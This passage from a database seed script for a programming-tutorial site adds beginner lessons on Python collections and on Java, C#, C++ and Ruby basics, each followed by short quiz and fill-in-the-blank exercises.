  await lesson(pyM3.id, "Lists", 1, `# Lists

A **list** is an ordered, mutable collection.

\`\`\`python
fruits = ["apple", "banana", "cherry"]
numbers = [1, 2, 3, 4, 5]
mixed = [1, "hello", True, 3.14]
\`\`\`

## Accessing and Slicing

\`\`\`python
fruits[0]     # "apple"
fruits[-1]    # "cherry" (last item)
fruits[1:3]   # ["banana", "cherry"]
fruits[:2]    # ["apple", "banana"]
\`\`\`

## Modifying Lists

\`\`\`python
fruits.append("date")       # Add to end
fruits.insert(1, "grape")   # Insert at index 1
fruits.remove("banana")     # Remove by value
fruits.pop()                # Remove and return last
fruits.pop(0)               # Remove and return first
fruits.sort()               # Sort in place
fruits.reverse()            # Reverse in place
len(fruits)                 # Length
"apple" in fruits           # True/False check
\`\`\`

## List Operations

\`\`\`python
a = [1, 2, 3]
b = [4, 5, 6]
c = a + b        # [1, 2, 3, 4, 5, 6]
d = a * 2        # [1, 2, 3, 1, 2, 3]
\`\`\`

## Unpacking

\`\`\`python
first, second, *rest = [1, 2, 3, 4, 5]
print(first)  # 1
print(rest)   # [3, 4, 5]
\`\`\``, [
    { type: "output-predict", prompt: 'items = [10, 20, 30, 40]\nprint(items[-1])', answer: "40" },
    { type: "quiz", prompt: "Which method adds an item to the end of a list?", options: ["add()", "append()", "push()", "insert()"], answer: "append()" },
    { type: "output-predict", prompt: 'print(len([1, 2, 3]))', answer: "3" },
  ]);

  await lesson(pyM3.id, "Dictionaries", 2, `# Dictionaries

A **dictionary** stores key-value pairs — like a real dictionary maps words to definitions.

\`\`\`python
person = {
    "name": "Alice",
    "age": 25,
    "city": "New York"
}
\`\`\`

## Accessing Values

\`\`\`python
person["name"]          # "Alice"
person.get("age")       # 25
person.get("phone", "N/A")  # "N/A" (default if missing)
\`\`\`

## Modifying Dictionaries

\`\`\`python
person["email"] = "alice@example.com"  # Add  / Update
del person["city"]                      # Delete
person.pop("age")                       # Remove and return

person.keys()      # dict_keys(["name", "email"])
person.values()    # dict_values(["Alice", "alice@example.com"])
person.items()     # dict_items([("name", "Alice"), ...])
\`\`\`

## Looping

\`\`\`python
for key in person:
    print(f"{key}: {person[key]}")

for key, value in person.items():
    print(f"{key}: {value}")
\`\`\`

## Dictionary Comprehension

\`\`\`python
squares = {x: x**2 for x in range(5)}
# {0: 0, 1: 1, 2: 4, 3: 9, 4: 16}
\`\`\`

## Nested Dictionaries

\`\`\`python
students = {
    "alice": {"grade": "A", "age": 20},
    "bob": {"grade": "B", "age": 22}
}
print(students["alice"]["grade"])  # "A"
\`\`\``, [
    { type: "output-predict", prompt: 'd = {"a": 1, "b": 2}\nprint(d["b"])', answer: "2" },
    { type: "quiz", prompt: "How do you safely access a dict key that might not exist?", options: ["dict[key]", "dict.get(key)", "dict.find(key)", "dict.access(key)"], answer: "dict.get(key)" },
    { type: "fill-blank", prompt: "To get all keys of a dictionary: dict.______()", answer: "keys" },
  ]);

  console.log("  ✓ Python lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     6. JAVA — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const javaM1 = await prisma.module.create({
    data: { languageId: java.id, title: "Java Fundamentals", description: "Understanding Java from scratch", order: 1 },
  });

  await lesson(javaM1.id, "Introduction to Java", 1, `# Introduction to Java

Java is one of the most widely used programming languages. It powers Android apps, enterprise software, and backend systems worldwide.

## Key Features

- **"Write Once, Run Anywhere"** — Java code runs on any platform that has the Java Virtual Machine (JVM)
- **Strictly typed** — You must declare what type each variable is
- **Object-Oriented** — Everything is organized into classes and objects
- **Verbose but clear** — More code to write, but very explicit

## Your First Java Program

\`\`\`java
public class Main {
    public static void main(String[] args) {
        System.out.println("Hello, World!");
    }
}
\`\`\`

Let's break this down:
| Part | Meaning |
|------|---------|
| \`public class Main\` | A class named Main (file must be Main.java) |
| \`public static void main(String[] args)\` | The entry point — where your program starts |
| \`System.out.println()\` | Prints text to the console |

## Why So Much Code?

Java is designed for large, complex applications. The structure may feel heavy for small programs, but it keeps huge codebases organized.

## Comments

\`\`\`java
// Single-line comment

/* Multi-line
   comment */

/** Javadoc comment — generates documentation */
\`\`\``, [
    { type: "quiz", prompt: "What does 'Write Once, Run Anywhere' mean?", options: ["Java code runs on any platform with JVM", "You only need to write one line", "Java code writes itself", "Java only runs once"], answer: "Java code runs on any platform with JVM" },
    { type: "fill-blank", prompt: "To print in Java: System.out.________(\"Hello\");", answer: "println" },
    { type: "quiz", prompt: "What is the entry point of a Java program?", options: ["start()", "run()", "main()", "init()"], answer: "main()" },
  ]);

  await lesson(javaM1.id, "Variables and Data Types", 2, `# Variables and Data Types

In Java, you MUST declare the type of every variable.

## Primitive Types

\`\`\`java
int age = 25;              // Integer (whole number)
double price = 9.99;       // Decimal number
float temp = 36.6f;        // Decimal (less precise, needs 'f')
boolean active = true;     // true or false
char grade = 'A';          // Single character (single quotes!)
long bigNumber = 123456789L; // Large integer (needs 'L')
\`\`\`

## Strings

Strings are NOT primitive — they're objects:

\`\`\`java
String name = "Alice";     // Double quotes for strings
String greeting = "Hello, " + name;  // Concatenation

// Useful String methods
name.length();             // 5
name.toUpperCase();        // "ALICE"
name.toLowerCase();        // "alice"
name.charAt(0);            // 'A'
name.contains("li");       // true
name.equals("Alice");      // true (use this, NOT ==)
name.substring(0, 3);      // "Ali"
\`\`\`

## Important: == vs .equals()

\`\`\`java
String a = "hello";
String b = "hello";

a == b;        // Compares references (sometimes works, unreliable)
a.equals(b);   // Compares actual content (ALWAYS use this!)
\`\`\`

## Type Casting

\`\`\`java
int x = 10;
double y = x;         // Automatic (widening): 10.0
int z = (int) 9.99;   // Manual (narrowing): 9

String num = "42";
int value = Integer.parseInt(num);  // 42
\`\`\`

## Constants

\`\`\`java
final double PI = 3.14159;  // Cannot be changed
\`\`\``, [
    { type: "quiz", prompt: "How do you compare two strings in Java?", options: ["==", ".equals()", ".compare()", ".is()"], answer: ".equals()" },
    { type: "fill-blank", prompt: "To create a constant in Java, use the ______ keyword", answer: "final" },
    { type: "quiz", prompt: "Which type stores decimal numbers in Java?", options: ["int", "double", "String", "boolean"], answer: "double" },
  ]);

  await lesson(javaM1.id, "Control Flow", 3, `# Control Flow

## If/Else

\`\`\`java
int score = 85;

if (score >= 90) {
    System.out.println("A");
} else if (score >= 80) {
    System.out.println("B");
} else if (score >= 70) {
    System.out.println("C");
} else {
    System.out.println("F");
}
\`\`\`

## Switch

\`\`\`java
String day = "Monday";

switch (day) {
    case "Monday":
        System.out.println("Start of the week");
        break;
    case "Friday":
        System.out.println("TGIF!");
        break;
    default:
        System.out.println("Regular day");
}
\`\`\`

## For Loop

\`\`\`java
for (int i = 0; i < 5; i++) {
    System.out.println(i);  // 0, 1, 2, 3, 4
}
\`\`\`

## While Loop

\`\`\`java
int count = 0;
while (count < 3) {
    System.out.println(count);
    count++;
}
\`\`\`

## Enhanced For Loop (for-each)

\`\`\`java
String[] fruits = {"apple", "banana", "cherry"};

for (String fruit : fruits) {
    System.out.println(fruit);
}
\`\`\`

## Do-While

\`\`\`java
int x = 10;
do {
    System.out.println(x);
    x++;
} while (x < 5);
// Prints 10 (runs once even though condition is false)
\`\`\``, [
    { type: "output-predict", prompt: 'int x = 3;\nif (x > 5) {\n    System.out.println("high");\n} else {\n    System.out.println("low");\n}', answer: "low" },
    { type: "quiz", prompt: "What does the enhanced for loop iterate over?", options: ["A number range", "Each element in an array/collection", "Object properties", "Characters"], answer: "Each element in an array/collection" },
    { type: "fill-blank", prompt: "In Java, the for-each loop uses the syntax: for (Type var : ____)", answer: "collection" },
  ]);

  // ── Java Module 2: OOP ──
  const javaM2 = await prisma.module.create({
    data: { languageId: java.id, title: "Object-Oriented Programming", description: "Classes, objects, inheritance, and more", order: 2 },
  });

  await lesson(javaM2.id, "Classes and Objects", 1, `# Classes and Objects

## What is a Class?

A **class** is a blueprint for creating objects. Think of it as a cookie cutter — the class defines the shape, and each cookie (object) is an instance.

\`\`\`java
public class Dog {
    // Fields (properties)
    String name;
    String breed;
    int age;

    // Constructor
    public Dog(String name, String breed, int age) {
        this.name = name;
        this.breed = breed;
        this.age = age;
    }

    // Method
    public void bark() {
        System.out.println(name + " says: Woof!");
    }

    public String info() {
        return name + " is a " + age + "-year-old " + breed;
    }
}
\`\`\`

## Creating Objects

\`\`\`java
Dog myDog = new Dog("Buddy", "Golden Retriever", 3);
myDog.bark();           // "Buddy says: Woof!"
System.out.println(myDog.info());
\`\`\`

## Key Concepts

- **Fields**: Variables inside a class
- **Constructor**: Special method called when creating an object
- **Methods**: Functions that belong to the class
- **\`this\`**: Refers to the current object
- **\`new\`**: Creates a new instance

## Access Modifiers

| Modifier | Visibility |
|----------|-----------|
| \`public\` | Accessible from anywhere |
| \`private\` | Only within the same class |
| \`protected\` | Same class + subclasses |
| (none) | Same package only |`, [
    { type: "quiz", prompt: "What is a class in Java?", options: ["A function", "A blueprint for creating objects", "A variable type", "A loop"], answer: "A blueprint for creating objects" },
    { type: "fill-blank", prompt: "To create a new object: Dog d = ______ Dog(\"Rex\", \"Lab\", 2);", answer: "new" },
    { type: "quiz", prompt: "What does 'this' refer to?", options: ["The class definition", "The current object", "The parent class", "The main method"], answer: "The current object" },
  ]);

  await lesson(javaM2.id, "Inheritance", 2, `# Inheritance

**Inheritance** lets a class inherit fields and methods from another class.

## Example

\`\`\`java
// Parent class
public class Animal {
    String name;

    public Animal(String name) {
        this.name = name;
    }

    public void eat() {
        System.out.println(name + " is eating");
    }
}

// Child class
public class Dog extends Animal {
    String breed;

    public Dog(String name, String breed) {
        super(name);  // Call parent constructor
        this.breed = breed;
    }

    public void bark() {
        System.out.println(name + " barks!");
    }
}
\`\`\`

\`\`\`java
Dog dog = new Dog("Rex", "Labrador");
dog.eat();    // Inherited from Animal: "Rex is eating"
dog.bark();   // Dog's own method: "Rex barks!"
\`\`\`

## Key Concepts

- \`extends\` — declares inheritance
- \`super()\` — calls the parent's constructor
- A child class gets all \`public\` and \`protected\` members from the parent
- Java only supports **single inheritance** (one parent class)

## Method Overriding

\`\`\`java
public class Cat extends Animal {
    public Cat(String name) {
        super(name);
    }

    @Override
    public void eat() {
        System.out.println(name + " nibbles delicately");
    }
}
\`\`\`

The \`@Override\` annotation tells Java you're intentionally replacing the parent's method.`, [
    { type: "quiz", prompt: "Which keyword is used for inheritance in Java?", options: ["inherits", "extends", "implements", "super"], answer: "extends" },
    { type: "fill-blank", prompt: "To call the parent class constructor, use ______()", answer: "super" },
    { type: "quiz", prompt: "Can a Java class extend multiple classes?", options: ["Yes", "No — only single inheritance"], answer: "No — only single inheritance" },
  ]);

  console.log("  ✓ Java lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     7. C# — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const csM1 = await prisma.module.create({
    data: { languageId: csharp.id, title: "C# Fundamentals", description: "Getting started with C#", order: 1 },
  });

  await lesson(csM1.id, "Introduction to C#", 1, `# Introduction to C#

C# (pronounced "C-sharp") is a modern, object-oriented language created by Microsoft. It's the language behind:
- **Unity game development**
- **.NET web applications**
- **Windows desktop apps**
- **Cloud services (Azure)**

## Your First C# Program

\`\`\`csharp
using System;

class Program
{
    static void Main()
    {
        Console.WriteLine("Hello, World!");
    }
}
\`\`\`

## Breaking It Down

| Part | Meaning |
|------|---------|
| \`using System;\` | Import the System namespace |
| \`class Program\` | Our program class |
| \`static void Main()\` | Entry point |
| \`Console.WriteLine()\` | Print to console with a new line |
| \`Console.Write()\` | Print WITHOUT a new line |

## Comments

\`\`\`csharp
// Single-line comment

/* Multi-line
   comment */

/// <summary>
/// XML documentation comment
/// </summary>
\`\`\`

## C# vs Java

C# is very similar to Java but with more modern features:
- Properties instead of getters/setters
- LINQ for data querying
- async/await built in
- Pattern matching`, [
    { type: "quiz", prompt: "Who created C#?", options: ["Google", "Apple", "Microsoft", "Meta"], answer: "Microsoft" },
    { type: "fill-blank", prompt: "To print in C#: Console.____________(\"Hello\");", answer: "WriteLine" },
    { type: "quiz", prompt: "What is C# commonly used for?", options: ["Only web pages", "Unity games, .NET apps, and cloud services", "Only databases", "Only mobile"], answer: "Unity games, .NET apps, and cloud services" },
  ]);

  await lesson(csM1.id, "Variables and Types", 2, `# Variables and Types

## Declaring Variables

\`\`\`csharp
int age = 25;
double price = 9.99;
string name = "Alice";
bool isActive = true;
char grade = 'A';

// Using var (type inferred)
var message = "Hello";  // Compiler figures out it's a string
\`\`\`

## Common Types

| Type | Description | Example |
|------|-------------|---------|
| \`int\` | Integer | 42 |
| \`double\` | Decimal | 3.14 |
| \`string\` | Text | "Hello" |
| \`bool\` | True/False | true |
| \`char\` | Single character | 'A' |
| \`decimal\` | Precise decimal | 19.99m |

## String Operations

\`\`\`csharp
string name = "Alice";

name.Length;           // 5
name.ToUpper();        // "ALICE"
name.ToLower();        // "alice"
name.Contains("li");   // true
name.Substring(0, 3);  // "Ali"
name.Replace("A", "E"); // "Elice"

// String interpolation (like f-strings)
string greeting = $"Hello, {name}! You are {age} years old.";

// Verbatim string (no escape processing)
string path = @"C:\\Users\\Alice\\Documents";
\`\`\`

## Type Conversion

\`\`\`csharp
string numStr = "42";
int num = int.Parse(numStr);            // 42
int num2 = Convert.ToInt32(numStr);     // 42

// Safe conversion (won't crash)
bool success = int.TryParse("abc", out int result);
// success = false, result = 0
\`\`\``, [
    { type: "quiz", prompt: "How do you safely parse a string to int in C#?", options: ["int.Parse()", "int.TryParse()", "Convert()", "(int)str"], answer: "int.TryParse()" },
    { type: "fill-blank", prompt: "C# string interpolation starts with: $\"Hello, {______}\"", answer: "name" },
    { type: "quiz", prompt: "What does the 'var' keyword do?", options: ["Creates a variable type", "Lets compiler infer the type", "Creates a variant", "Nothing"], answer: "Lets compiler infer the type" },
  ]);

  await lesson(csM1.id, "Control Flow and Loops", 3, `# Control Flow and Loops

## If/Else

\`\`\`csharp
int score = 85;

if (score >= 90)
    Console.WriteLine("A");
else if (score >= 80)
    Console.WriteLine("B");
else
    Console.WriteLine("C");
\`\`\`

## Switch (Modern C#)

\`\`\`csharp
// Traditional switch
switch (day)
{
    case "Monday":
        Console.WriteLine("Work");
        break;
    case "Saturday":
    case "Sunday":
        Console.WriteLine("Weekend!");
        break;
    default:
        Console.WriteLine("Midweek");
        break;
}

// Switch expression (C# 8+)
string result = score switch
{
    >= 90 => "A",
    >= 80 => "B",
    >= 70 => "C",
    _ => "F"
};
\`\`\`

## For Loop

\`\`\`csharp
for (int i = 0; i < 5; i++)
{
    Console.WriteLine(i);
}
\`\`\`

## Foreach

\`\`\`csharp
string[] fruits = { "apple", "banana", "cherry" };

foreach (string fruit in fruits)
{
    Console.WriteLine(fruit);
}
\`\`\`

## While and Do-While

\`\`\`csharp
int count = 0;
while (count < 3)
{
    Console.WriteLine(count);
    count++;
}

do
{
    Console.WriteLine("Runs at least once");
} while (false);
\`\`\``, [
    { type: "output-predict", prompt: 'int x = 7;\nif (x % 2 == 0)\n    Console.WriteLine("even");\nelse\n    Console.WriteLine("odd");', answer: "odd" },
    { type: "quiz", prompt: "What is the C# keyword for iterating over a collection?", options: ["for each", "foreach", "for_each", "iterate"], answer: "foreach" },
    { type: "fill-blank", prompt: "The default case in a switch expression uses the __ pattern", answer: "_" },
  ]);

  // ── C# Module 2: OOP ──
  const csM2 = await prisma.module.create({
    data: { languageId: csharp.id, title: "Object-Oriented C#", description: "Classes, properties, interfaces, and LINQ", order: 2 },
  });

  await lesson(csM2.id, "Classes and Properties", 1, `# Classes and Properties

## Basic Class

\`\`\`csharp
public class Person
{
    // Properties (auto-implemented)
    public string Name { get; set; }
    public int Age { get; set; }

    // Constructor
    public Person(string name, int age)
    {
        Name = name;
        Age = age;
    }

    // Method
    public string Introduce()
    {
        return $"Hi, I'm {Name}, age {Age}";
    }
}
\`\`\`

\`\`\`csharp
var p = new Person("Alice", 25);
Console.WriteLine(p.Introduce());
Console.WriteLine(p.Name);
\`\`\`

## Properties vs Fields

In C#, use **properties** (with get/set) instead of public fields:

\`\`\`csharp
// Property with validation
private int _age;
public int Age
{
    get { return _age; }
    set
    {
        if (value >= 0) _age = value;
    }
}

// Read-only property
public string FullName => $"{FirstName} {LastName}";
\`\`\`

## Object Initializer

\`\`\`csharp
var person = new Person
{
    Name = "Bob",
    Age = 30
};
\`\`\``, [
    { type: "quiz", prompt: "What is a property in C#?", options: ["A public field", "A getter/setter accessor", "A method", "A class"], answer: "A getter/setter accessor" },
    { type: "fill-blank", prompt: "Auto-implemented property: public string Name { get; ______; }", answer: "set" },
    { type: "quiz", prompt: "Which is preferred in C# — public fields or properties?", options: ["Public fields", "Properties", "Neither", "Both equally"], answer: "Properties" },
  ]);

  await lesson(csM2.id, "Inheritance and Interfaces", 2, `# Inheritance and Interfaces

## Inheritance

\`\`\`csharp
public class Animal
{
    public string Name { get; set; }

    public virtual void Speak()
    {
        Console.WriteLine($"{Name} makes a sound");
    }
}

public class Dog : Animal
{
    public override void Speak()
    {
        Console.WriteLine($"{Name} says: Woof!");
    }
}

public class Cat : Animal
{
    public override void Speak()
    {
        Console.WriteLine($"{Name} says: Meow!");
    }
}
\`\`\`

\`\`\`csharp
Animal dog = new Dog { Name = "Buddy" };
dog.Speak();  // "Buddy says: Woof!"
\`\`\`

## Interfaces

An interface defines a contract — a set of methods a class MUST implement:

\`\`\`csharp
public interface IShape
{
    double Area();
    double Perimeter();
}

public class Circle : IShape
{
    public double Radius { get; set; }

    public double Area() => Math.PI * Radius * Radius;
    public double Perimeter() => 2 * Math.PI * Radius;
}
\`\`\`

A class can implement **multiple interfaces** (but only inherit from one class).

## Abstract Classes

\`\`\`csharp
public abstract class Shape
{
    public abstract double Area();  // Must be implemented

    public void Describe()  // Can have concrete methods
    {
        Console.WriteLine($"Area: {Area()}");
    }
}
\`\`\``, [
    { type: "quiz", prompt: "What keyword denotes inheritance in C#?", options: ["extends", ": (colon)", "inherits", "->"], answer: ": (colon)" },
    { type: "quiz", prompt: "Can a C# class implement multiple interfaces?", options: ["Yes", "No"], answer: "Yes" },
    { type: "fill-blank", prompt: "To allow a method to be overridden, mark it as ________", answer: "virtual" },
  ]);

  console.log("  ✓ C# lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8. C++ — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const cppM1 = await prisma.module.create({
    data: { languageId: cpp.id, title: "C++ Fundamentals", description: "Getting started with C++", order: 1 },
  });

  await lesson(cppM1.id, "Introduction to C++", 1, `# Introduction to C++

C++ is a powerful, high-performance language. It's used to build:
- **Game engines** (Unreal Engine, Unity's core)
- **Operating systems** (Windows, Linux kernel components)
- **Browsers** (Chrome, Firefox)
- **Embedded systems** (cars, robots, IoT)

## Your First C++ Program

\`\`\`cpp
#include <iostream>
using namespace std;

int main() {
    cout << "Hello, World!" << endl;
    return 0;
}
\`\`\`

## Breaking It Down

| Part | Meaning |
|------|---------|
| \`#include <iostream>\` | Import input/output library |
| \`using namespace std;\` | Use the standard namespace |
| \`int main()\` | Entry point |
| \`cout <<\` | Output (print) |
| \`endl\` | New line |
| \`return 0;\` | Program ended successfully |

## Input and Output

\`\`\`cpp
string name;
cout << "What's your name? ";
cin >> name;
cout << "Hello, " << name << "!" << endl;
\`\`\`

## Comments

\`\`\`cpp
// Single line comment

/* Multi-line
   comment */
\`\`\``, [
    { type: "quiz", prompt: "What does #include <iostream> do?", options: ["Creates a header", "Includes the input/output library", "Starts the program", "Defines a variable"], answer: "Includes the input/output library" },
    { type: "fill-blank", prompt: "To output text in C++: ______ << \"Hello\";", answer: "cout" },
    { type: "quiz", prompt: "What value does main() return for success?", options: ["-1", "1", "0", "true"], answer: "0" },
  ]);

  await lesson(cppM1.id, "Variables and Data Types", 2, `# Variables and Data Types

## Basic Types

\`\`\`cpp
int age = 25;              // Integer
double price = 9.99;       // Decimal (double precision)
float temp = 36.6f;        // Decimal (single precision)
char grade = 'A';          // Single character
bool active = true;        // true or false
string name = "Alice";     // Text (needs #include <string>)
\`\`\`

## Constants

\`\`\`cpp
const double PI = 3.14159;
// PI = 3; // ERROR! Cannot modify a const
\`\`\`

## Type Sizes

| Type | Size | Range |
|------|------|-------|
| \`int\` | 4 bytes | ~±2 billion |
| \`double\` | 8 bytes | Very large decimals |
| \`char\` | 1 byte | One character |
| \`bool\` | 1 byte | true/false |

## Arithmetic

\`\`\`cpp
int a = 10, b = 3;
a + b;    // 13
a - b;    // 7
a * b;    // 30
a / b;    // 3 (integer division!)
a % b;    // 1 (remainder)

// For decimal division, at least one operand must be double
double result = 10.0 / 3;  // 3.333...
\`\`\`

## Type Casting

\`\`\`cpp
int x = 10;
double y = static_cast<double>(x);  // Safe conversion
int z = static_cast<int>(9.99);     // 9 (truncated)

// C-style (older, avoid)
int w = (int)9.99;
\`\`\``, [
    { type: "quiz", prompt: "What is the result of 10/3 in C++ if both are int?", options: ["3.33", "3", "4", "Error"], answer: "3" },
    { type: "fill-blank", prompt: "To create a constant in C++, use the ______ keyword", answer: "const" },
    { type: "quiz", prompt: "Which type is used for single characters?", options: ["string", "char", "character", "letter"], answer: "char" },
  ]);

  await lesson(cppM1.id, "Control Flow", 3, `# Control Flow

## If/Else

\`\`\`cpp
int score = 85;

if (score >= 90) {
    cout << "A" << endl;
} else if (score >= 80) {
    cout << "B" << endl;
} else {
    cout << "C" << endl;
}
\`\`\`

## For Loop

\`\`\`cpp
for (int i = 0; i < 5; i++) {
    cout << i << " ";
}
// Output: 0 1 2 3 4
\`\`\`

## While Loop

\`\`\`cpp
int count = 0;
while (count < 3) {
    cout << count << endl;
    count++;
}
\`\`\`

## Range-Based For (C++11)

\`\`\`cpp
#include <vector>

vector<string> fruits = {"apple", "banana", "cherry"};

for (const string& fruit : fruits) {
    cout << fruit << endl;
}
\`\`\`

## Switch

\`\`\`cpp
int day = 3;
switch (day) {
    case 1: cout << "Monday"; break;
    case 2: cout << "Tuesday"; break;
    case 3: cout << "Wednesday"; break;
    default: cout << "Other day";
}
\`\`\``, [
    { type: "output-predict", prompt: 'int x = 4;\nif (x % 2 == 0) {\n    cout << "even";\n} else {\n    cout << "odd";\n}', answer: "even" },
    { type: "quiz", prompt: "What container type is typically used for dynamic arrays in C++?", options: ["array", "list", "vector", "deque"], answer: "vector" },
    { type: "fill-blank", prompt: "Range-based for loop syntax: for (auto item : ______)", answer: "container" },
  ]);

  // ── C++ Module 2: Functions & Memory ──
  const cppM2 = await prisma.module.create({
    data: { languageId: cpp.id, title: "Functions & Memory", description: "Functions, pointers, and memory management", order: 2 },
  });

  await lesson(cppM2.id, "Functions", 1, `# Functions

## Defining Functions

\`\`\`cpp
// Function declaration (prototype)
int add(int a, int b);

// Function definition
int add(int a, int b) {
    return a + b;
}

// Using it
int result = add(3, 5);  // 8
\`\`\`

## Void Functions

\`\`\`cpp
void greet(string name) {
    cout << "Hello, " << name << "!" << endl;
    // No return needed
}
\`\`\`

## Default Parameters

\`\`\`cpp
void greet(string name, string greeting = "Hello") {
    cout << greeting << ", " << name << "!" << endl;
}

greet("Alice");            // "Hello, Alice!"
greet("Bob", "Bonjour");   // "Bonjour, Bob!"
\`\`\`

## Pass by Reference

\`\`\`cpp
// Pass by value (copy — original not changed)
void doubleVal(int x) {
    x = x * 2;  // Only changes the copy
}

// Pass by reference (original IS changed)
void doubleRef(int& x) {
    x = x * 2;  // Changes the original
}

int num = 5;
doubleVal(num);
cout << num;  // Still 5

doubleRef(num);
cout << num;  // Now 10
\`\`\`

## Function Overloading

\`\`\`cpp
int add(int a, int b) { return a + b; }
double add(double a, double b) { return a + b; }
string add(string a, string b) { return a + b; }

add(1, 2);         // Calls int version
add(1.5, 2.5);     // Calls double version
add("Hi ", "there"); // Calls string version
\`\`\``, [
    { type: "quiz", prompt: "What does & mean in a function parameter?", options: ["Address of", "Pass by reference", "Pointer", "Bitwise AND"], answer: "Pass by reference" },
    { type: "output-predict", prompt: "int square(int x) { return x * x; }\ncout << square(6);", answer: "36" },
    { type: "quiz", prompt: "Can two functions in C++ have the same name?", options: ["Never", "Yes, if they have different parameters", "Only in different files", "Only with templates"], answer: "Yes, if they have different parameters" },
  ]);

  await lesson(cppM2.id, "Pointers", 2, `# Pointers

A **pointer** stores the memory address of a variable. This is C++'s superpower — and its biggest source of bugs.

## Basics

\`\`\`cpp
int x = 42;
int* ptr = &x;    // ptr stores the address of x

cout << x;       // 42 (the value)
cout << &x;      // 0x7ffd... (the address)
cout << ptr;     // Same address
cout << *ptr;    // 42 (dereferencing — get the value at that address)
\`\`\`

## Operators

| Operator | Name | Purpose |
|----------|------|---------|
| \`&\` | Address-of | Gets the memory address |
| \`*\` | Dereference | Gets the value at an address |

## Modifying Through Pointers

\`\`\`cpp
int x = 10;
int* ptr = &x;

*ptr = 20;       // Now x is 20
cout << x;       // 20
\`\`\`

## Null Pointers

\`\`\`cpp
int* ptr = nullptr;  // Points to nothing (safe)

if (ptr != nullptr) {
    cout << *ptr;    // Only access if not null
}
\`\`\`

## Dynamic Memory

\`\`\`cpp
// Allocate on the heap
int* num = new int(42);
cout << *num;  // 42

// ALWAYS free when done
delete num;
num = nullptr;

// Dynamic arrays
int* arr = new int[5];
arr[0] = 10;
delete[] arr;  // Free array memory
\`\`\`

⚠️ Every \`new\` must have a matching \`delete\`. Forgetting = **memory leak**.`, [
    { type: "quiz", prompt: "What does a pointer store?", options: ["A value", "A memory address", "A type name", "A function"], answer: "A memory address" },
    { type: "fill-blank", prompt: "To get the address of variable x, use: ____x", answer: "&" },
    { type: "quiz", prompt: "What happens if you forget to 'delete' allocated memory?", options: ["Nothing", "Memory leak", "Auto-cleanup", "Crash immediately"], answer: "Memory leak" },
  ]);

  console.log("  ✓ C++ lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     8a. RUBY — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const ruby = await prisma.language.create({
    data: {
      name: "Ruby",
      slug: "ruby",
      description: "A dynamic, elegant programming language focused on simplicity and productivity. Ruby powers the Ruby on Rails web framework.",
      icon: "ruby",
      color: "#CC342D",
      difficulty: "beginner",
      order: 8,
      useCases: ["Web development (Rails)", "Scripting & automation", "DevOps tools", "Prototyping"],
      strengths: ["Elegant syntax", "Developer happiness", "Rails framework", "Great community", "Productive"],
    },
  });

  const rubyM1 = await prisma.module.create({
    data: { languageId: ruby.id, title: "Ruby Basics", description: "Learn the fundamentals of Ruby programming", order: 1 },
  });

  await lesson(rubyM1.id, "Hello Ruby", 1, `# Hello Ruby

Ruby is a language designed for programmer happiness. It reads almost like English!

## Your First Ruby Program

\`\`\`ruby
puts "Hello, World!"
\`\`\`

\`puts\` prints text to the screen followed by a new line.

## Variables

In Ruby, you don't need to declare types — Ruby figures it out:

\`\`\`ruby
name = "Alice"
age = 25
pi = 3.14
is_student = true
\`\`\`

## String Interpolation

\`\`\`ruby
name = "Alice"
puts "Hello, #{name}!"  # Hello, Alice!
\`\`\`

Use \`#{}\` inside double-quoted strings to insert variables.

## Comments

\`\`\`ruby
# This is a single-line comment

=begin
This is a
multi-line comment
=end
\`\`\``, [
    { type: "quiz", prompt: "What does 'puts' do in Ruby?", options: ["Reads input", "Prints text with newline", "Defines a variable", "Creates a loop"], answer: "Prints text with newline" },
    { type: "fill-blank", prompt: 'To interpolate a variable name in a string: "Hello, #{____}!"', answer: "name" },
    { type: "quiz", prompt: "Do you need to declare variable types in Ruby?", options: ["Yes, always", "No, Ruby infers them", "Only for numbers", "Only for strings"], answer: "No, Ruby infers them" },
  ]);

  await lesson(rubyM1.id, "Numbers and Strings", 2, `# Numbers and Strings

## Number Types

\`\`\`ruby
x = 42        # Integer
y = 3.14      # Float

puts x + y    # 45.14
puts 10 / 3   # 3 (integer division)
puts 10.0 / 3 # 3.3333...
\`\`\`

## Useful String Methods

\`\`\`ruby
str = "hello world"

str.upcase       # "HELLO WORLD"
str.capitalize   # "Hello world"
str.length       # 11
str.reverse      # "dlrow olleh"
str.include?("world")  # true
str.gsub("world", "Ruby")  # "hello Ruby"
\`\`\`

## Converting Types

\`\`\`ruby
"42".to_i    # 42 (string to integer)
"3.14".to_f  # 3.14 (string to float)
42.to_s      # "42" (number to string)
\`\`\``, [
    { type: "quiz", prompt: "What does 10 / 3 return in Ruby?", options: ["3.33", "3", "4", "Error"], answer: "3" },
    { type: "fill-blank", prompt: 'To convert "42" to an integer: "42".____', answer: "to_i" },
    { type: "quiz", prompt: "What does 'hello'.reverse return?", options: ["hello", "olleh", "HELLO", "Error"], answer: "olleh" },
  ]);

  await lesson(rubyM1.id, "Arrays and Hashes", 3, `# Arrays and Hashes

## Arrays

\`\`\`ruby
fruits = ["apple", "banana", "cherry"]

fruits[0]          # "apple"
fruits.push("date") # Add to end
fruits.length      # 4
fruits.include?("banana")  # true
\`\`\`

## Iterating

\`\`\`ruby
fruits.each do |fruit|
  puts fruit
end

# Or shorter:
fruits.each { |f| puts f }
\`\`\`

## Hashes (like dictionaries)

\`\`\`ruby
person = {
  name: "Alice",
  age: 25,
  city: "Paris"
}

puts person[:name]  # "Alice"
person[:email] = "alice@example.com"  # Add new key
\`\`\`

## Iterating Hashes

\`\`\`ruby
person.each do |key, value|
  puts "#{key}: #{value}"
end
\`\`\``, [
    { type: "quiz", prompt: "How do you access the first element of an array in Ruby?", options: ["fruits.first", "fruits[0]", "fruits(0)", "Both A and B"], answer: "Both A and B" },
    { type: "fill-blank", prompt: "To add an element to the end of an array: fruits.____(\"date\")", answer: "push" },
    { type: "quiz", prompt: "How do you access a hash value with key :name?", options: ["person.name", "person[:name]", "person['name']", "person{name}"], answer: "person[:name]" },
  ]);

  const rubyM2 = await prisma.module.create({
